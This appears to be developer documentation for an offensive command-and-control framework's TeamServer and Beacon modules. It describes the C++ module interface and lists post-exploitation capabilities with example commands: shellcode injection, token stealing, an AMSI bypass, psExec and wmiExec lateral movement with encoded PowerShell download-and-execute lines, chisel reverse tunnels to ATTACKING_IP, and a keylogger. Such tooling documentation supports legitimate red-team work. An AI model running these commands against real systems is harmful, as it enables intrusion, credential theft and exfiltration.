# Introduction

Modules are additional functionalities for the TeamServer and the Beacon. They are libraries loaded dynamically at runtime. On the Beacon side, they never touch the disk.

They should be compiled in three ways:

* Linux library (.so) for the TeamServer, which are loaded by the TeamServer at startup. They are stored in TeamServerModules.

![image](https://github.com/user-attachments/assets/080b03b8-91be-4f24-950c-97e3c79728e3)

![image](https://github.com/user-attachments/assets/1ba426b0-73da-4185-92c9-a31241363192)

* Linux library (.so) for the Beacon, which are loaded by the Beacon when sent with the loadModule instruction. When compiled for this purpose, they don't contain any static strings and include only the necessary functions.

![image](https://github.com/user-attachments/assets/133fcb48-fe4c-4ce4-b44c-132c13fea83e)

* Windows library (.dll) for the Beacon, which are loaded by the Beacon when sent with the loadModule instruction. When compiled for this purpose, they don't contain any static strings and include only the necessary functions.

![image](https://github.com/user-attachments/assets/b98c0544-498c-43bb-b2b3-d5cebc397d6b)

The same files are compile in 3 different ways for OPSEC considerations.

# Implementation

Modules are classes inheriting from ModuleCmd that implement 5 members functions and export a constructor function named moduleNameConstuctor:

![image](https://github.com/user-attachments/assets/487da9ef-c3ee-4d4d-a70c-50f6df716e1e)

```
virtual int init(std::vector<std::string>& splitedCmd, C2Message& c2Message) = 0;
virtual int process(C2Message& c2Message, C2Message& c2RetMessage) = 0;
virtual int followUp(const C2Message &c2RetMessage) {return 0;};
virtual int errorCodeToMsg(const C2Message &c2RetMessage, std::string& errorMsg) {return 0;};
virtual int recurringExec (C2Message& c2RetMessage) {return 0;};
```

## init

```
init(std::vector<std::string>& splitedCmd, C2Message& c2Message)
```

Executed TeamServer side. Prepare the message send to the beacon. It can contain strings that are not embedded in the module send to the beacon when compiled in release mode.

## process

```
int process(C2Message& c2Message, C2Message& c2RetMessage)
```

Executed in Beacon side. Performe the main functionalities, the result is store in RetMessage. It shouldn't contain any static strings, if an error occur it fills the errorCode of C2Message.

## followUp

```
int followUp(const C2Message &c2RetMessage)
```

Executed TeamServer side in case their is some action to be taken after the execution (Beacon side) of the module. For exemple in the case of download, the followUp is in charge of saving the file into disk. It can be omitted if their is nothing to do for a specific module.

## errorCodeToMsg

```
int errorCodeToMsg(const C2Message &c2RetMessage, std::string& errorMsg)
```

Executed TeamServer side, translate any error code into the associated message to be send to the client.

## recurringExec

```
int recurringExec (C2Message& c2RetMessage)
```

Executed Beacon side in the case where their is a recurring action to be taken. For exemple the KeyLogger send any additional key pressed to the TeamServer each time their is a new communication made from the Beacon to the TeamServer.

# Inherent Modules

Beacon spawn with whose modules already loaded, they are statically linked at runtime:

| Modules          | Description      |
| :--------------- | :--------------- |
| loadModule       |Load module DLL file on the memory of the beacon, giving the beacon this capability.<br>Load the DLL from the given path, if it's not found try the default ../Modules/ path.exemple:<br> - loadModule /tools/PrintWorkingDirectory.dll|
| unloadModule     |Unload module DLL loaded by loadModule.|
| socks            |Start a socks5 server on the TeamServer and tunnel the traffic to the Beacon.<br>The tunneling is done using the communication protocol of the beacon.<br>Only one socks5 server can be opened at a time.<br>exemple:<br> - socks start 1080 <br> - socks stop|
| listener         |Start a tcp or smb listener on the beacon.|
| sleep            |Set the sleep time in sec for the beacon.|
| end              |Stop the beacon.|

# Additional Modules

Those modules are provided with the Release, as DLL/SO. They can be specific for Windows or Linux:

| Modules          | Description      |
| :--------------- | :--------------- |
| assemblyExec     |Execute shellcode in a process (notepad.exe), wait for the end of execution or a timeout (120 sec). Retrieve the output.<br>Use -r to use a shellcode file.<br>If -e or -d are given, use donut to create the shellcode.<br>exemple:<br>- assemblyExec -r ./shellcode.bin<br>- assemblyExec -e ./program.exe arg1 arg2...<br>- assemblyExec -e ./Seatbelt.exe -group=system<br>- assemblyExec -d ./test.dll method arg1 arg2...|
| upload           |Upload a file from the attacker machine to the victime machine<br>exemple:<br>- upload c:\temp\toto.exe c:\temp\toto.exe|
| download         |Download a file from victime machine to the attacker machine<br>exemple:<br>- download c:\temp\toto.exe c:\temp\toto.exe|
| run              |Run new process on the system.<br>If the cmd is a system cmd use the following syntax 'cmd /c command'.<br>The beacon wait for the cmd to end and provide the output.'<br>exemple:<br> - run whoami<br> - run cmd /c dir<br> - run .\Seatbelt.exe -group=system|
| inject           |Inject shellcode in the pid process. For linux must be root or at least have ptrace capability.<br>No output is provided.<br>Use -r to use a shellcode file.<br>If -e or -d are given, use donut to create the shellcode.<br>If pid is negative a new process is created for the injection.<br>exemple:<br>- inject -r ./calc.bin 2568<br>- inject -e ./beacon.exe pid arg1 arg2<br>- inject -d ./calc.dll pid method arg1 arg2|
| pwd              |PrintWorkingDirectory|
| cd               |ChangeDirectory|
| ls               |ListDirectory|
| ps               |ListProcesses|
| makeToken        |Create a token from user and password and impersonate it. <br>exemple:<br>- makeToken DOMAIN\Username Password|
| rev2self         |Drop the impersonation of a token, created with makeToken<br>exemple:<br>- rev2self|
| stealToken       |Steal a token and impersonate the it. You must have administrator privilege. <br>exemple:<br>- stealToken pid|
| coffLoader       |Load a .o coff file and execute it.<br>Coff take packed argument as entry, you get to specify the type as a string of [Z,z,s,i] for wstring, string, short, int.<br>exemple:<br>- coffLoader ./dir.x64.o go Zs c:\ 0<br>- coffLoader ./whoami.x64.o|
| powershell       | Execute a powershell command.<br>To be sure to get the output of the commande do 'cmd | write-output'.<br>You can import module using -i, added as New-Module at every execution.<br>You run scripts using -s.<br>AMSI bypass by patching the amsi.dll will work once for all.<br>exemple:<br> - powershell whoami  |write-output<br> - powershell import-module PowerUpSQL.ps1; Get-SQLConnectionObject<br> - powershell -i /tmp/PowerUpSQL.ps1 <br> - powershell -s /tmp/script.ps1|
| kerberosUseTicket|Import a kerberos ticket from a file to the curent LUID. <br>exemple:<br>- KerberosUseTicket /tmp/ticket.kirbi<br>|
| psExec           |Create an exe on an SMB share of the victime and a service to launch this exec using system. <br>The exe must be a service binary or inject into another process. <br>You must have the right kerberos tickets. <br>exemple:<br>- psExec m3dc.cyber.local /tmp/implant.exe<br>- psExec 10.9.20.10 /tmp/implant.exe|
| wmiExec          |Execute a command through Windows Management Instrumentation (WMI). <br>The user have to be administrator of the remote machine. <br>Can be use with credentials or with kerberos authentication. <br>To use with kerberos, the ticket must be in memory (use Rubeus). <br>exemple:<br>- wmiExec -u DOMAIN\Username Password target powershell.exe -nop -w hidden -e SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAE4AZQB0AC4AV<br>- wmiExec -k DOMAIN\dc target powershell.exe -nop -w hidden -e SQBFAFgAIAAoACgAbgBlAHcALQBvAGIAagBlAGMAdAAgAE4AZQB0AC4AV|
| spawnAs          |Launch a new process as another user, with the given credentials. <br>exemple:<br>- spawnAs DOMAIN\Username Password powershell.exe -nop -w hidden -e SQBFAFgAIAAoACgA...<br>- spawnAs .\Administrator Password C:\Users\Public\Documents\implant.exe|
| chisel           |Launch chisel in a thread on the remote server.<br>No output is provided.<br>exemple:<br>- chisel status<br>- chisel stop pid<br>Reverse Socks Proxy:<br>- chisel /tools/chisel.exe client ATTACKING_IP:LISTEN_PORT R:socks<br>- On the attacking machine: chisel server -p LISTEN_PORT --reverse<br>Remote Port Forward:<br>- chisel /tools/chisel.exe client ATTACKING_IP:LISTEN_PORT R:LOCAL_PORT:TARGET_IP:REMOT_PORT<br>- On the attacking machine: chisel server -p LISTEN_PORT --reverse|
| tree             |Tree|

